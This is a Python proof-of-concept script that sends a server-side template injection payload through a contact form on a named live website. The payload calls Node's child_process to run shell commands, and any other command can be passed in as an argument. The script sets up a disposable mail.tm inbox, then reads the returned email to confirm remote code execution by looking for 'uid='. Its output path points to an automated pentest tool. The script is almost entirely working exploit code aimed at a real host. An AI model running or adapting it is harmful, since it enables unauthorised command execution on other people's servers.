import urllib.request, urllib.error, json, time, ssl, random, string, sys
ctx = ssl.create_default_context()
def jreq(url, data=None, method=None, token=None, timeout=25):
    h={"Content-Type":"application/json","Accept":"application/json"}
    if token: h["Authorization"]="Bearer "+token
    body=json.dumps(data).encode() if data is not None else None
    r=urllib.request.Request(url,data=body,method=method or ("POST" if data is not None else "GET"),headers=h)
    try:
        with urllib.request.urlopen(r,timeout=timeout,context=ctx) as resp:
            raw=resp.read()
            try: return resp.status,json.loads(raw)
            except: return resp.status,raw[:300]
    except urllib.error.HTTPError as e:
        raw=e.read()
        try: return e.code,json.loads(raw)
        except: return e.code,raw[:300]
    except Exception as e:
        return "ERR",str(e)
def rand(n=8): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(n))

PAYLOAD = sys.argv[1] if len(sys.argv)>1 else '{{range.constructor("return global.process.mainModule.require(\'child_process\').execSync(\'id\').toString()")()}}'
print("PAYLOAD:", PAYLOAD)

st,dom=jreq("https://api.mail.tm/domains")
items=dom.get('hydra:member',[]) if isinstance(dom,dict) else (dom if isinstance(dom,list) else [])
domain=items[0].get('domain') if isinstance(items[0],dict) else str(items[0])
addr=f"qa{rand()}@{domain}"; pw="Str0ngPass!"+rand(4)
print("inbox:",addr); print("create:",jreq("https://api.mail.tm/accounts",{"address":addr,"password":pw})[0])
st,tok=jreq("https://api.mail.tm/token",{"address":addr,"password":pw}); token=tok.get("token")

body={"name":PAYLOAD,"email":addr,"company":"QA SSTI","industry":"IT","priority":"Security","message":"ssti test"}
st,resp=jreq("https://ami.kodegiri.com/api/walkthrough",body)
print("walkthrough:",st,resp)

found=None
for i in range(7):
    time.sleep(6)
    st,msgs=jreq("https://api.mail.tm/messages",token=token)
    members=msgs if isinstance(msgs,list) else (msgs.get('hydra:member',[]) if isinstance(msgs,dict) else [])
    print(f"t+{(i+1)*10}s messages={len(members)}")
    if members: found=members[0]; break
if found:
    st,full=jreq(f"https://api.mail.tm/messages/{found['id']}",token=token)
    txt=full.get("text") or ""
    html=(full.get("html")[0] if isinstance(full.get("html"),list) else (full.get("html") or ""))
    print("SUBJECT:",full.get("subject"))
    print("--- TEXT (first 900) ---"); print(txt[:900])
    print("--- RCE CHECK ---")
    print("uid_in_text:", "uid=" in txt)
    print("rce_attempt_in_json:", "child_process" in json.dumps(full))
    open(r"D:\toolsAI\autopentest-ai\poc_screenshots\ssti_email.json","w",encoding="utf-8").write(json.dumps(full,indent=2,ensure_ascii=False))
else:
    print("no email (template mungkin error / walkthrough gagal)")


